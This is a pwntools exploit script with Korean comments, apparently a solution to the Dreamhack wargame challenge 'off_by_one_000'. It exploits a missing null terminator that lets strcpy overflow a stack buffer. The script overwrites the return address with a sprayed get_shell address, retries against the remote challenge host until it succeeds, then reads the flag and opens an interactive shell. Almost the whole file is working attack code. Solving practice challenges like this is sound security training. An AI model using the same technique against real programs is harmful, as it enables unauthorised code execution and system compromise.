# =====================================================================
# off_by_one_000 (Dreamhack) - strcpy 널 미종단 → 스택 오버플로우
# ---------------------------------------------------------------------
# read(0, cp_name, 256) 로 전역 버퍼를 널 종단 없이 꽉 채움.
# cpy() 의 strcpy(real_name[256], cp_name) 가 널을 만날 때까지 복사하여
# real_name 경계를 넘어 저장된 RET 까지 덮어씀.
# get_shell 주소를 64번 스프레이해 RET 정렬 오차를 흡수(브루트포스 루프).
#   sendafter(': ', p32(get_shell)*64)
# PWN 마커를 받으면 성공으로 보고 interactive 진입.
# =====================================================================
from pwn import *
e = ELF('./off_by_one_000')
get_shell = e.symbols['get_shell']
while True:
    #p = process('./off_by_one_000')
    p = remote('host3.dreamhack.games', 9139)
    p.sendafter(b': ', p32(get_shell)*64)
    p.sendline(b'echo PWN; cat flag')
    if b'PWN' in p.recvrepeat(0.3):
        p.interactive(); break
    p.close()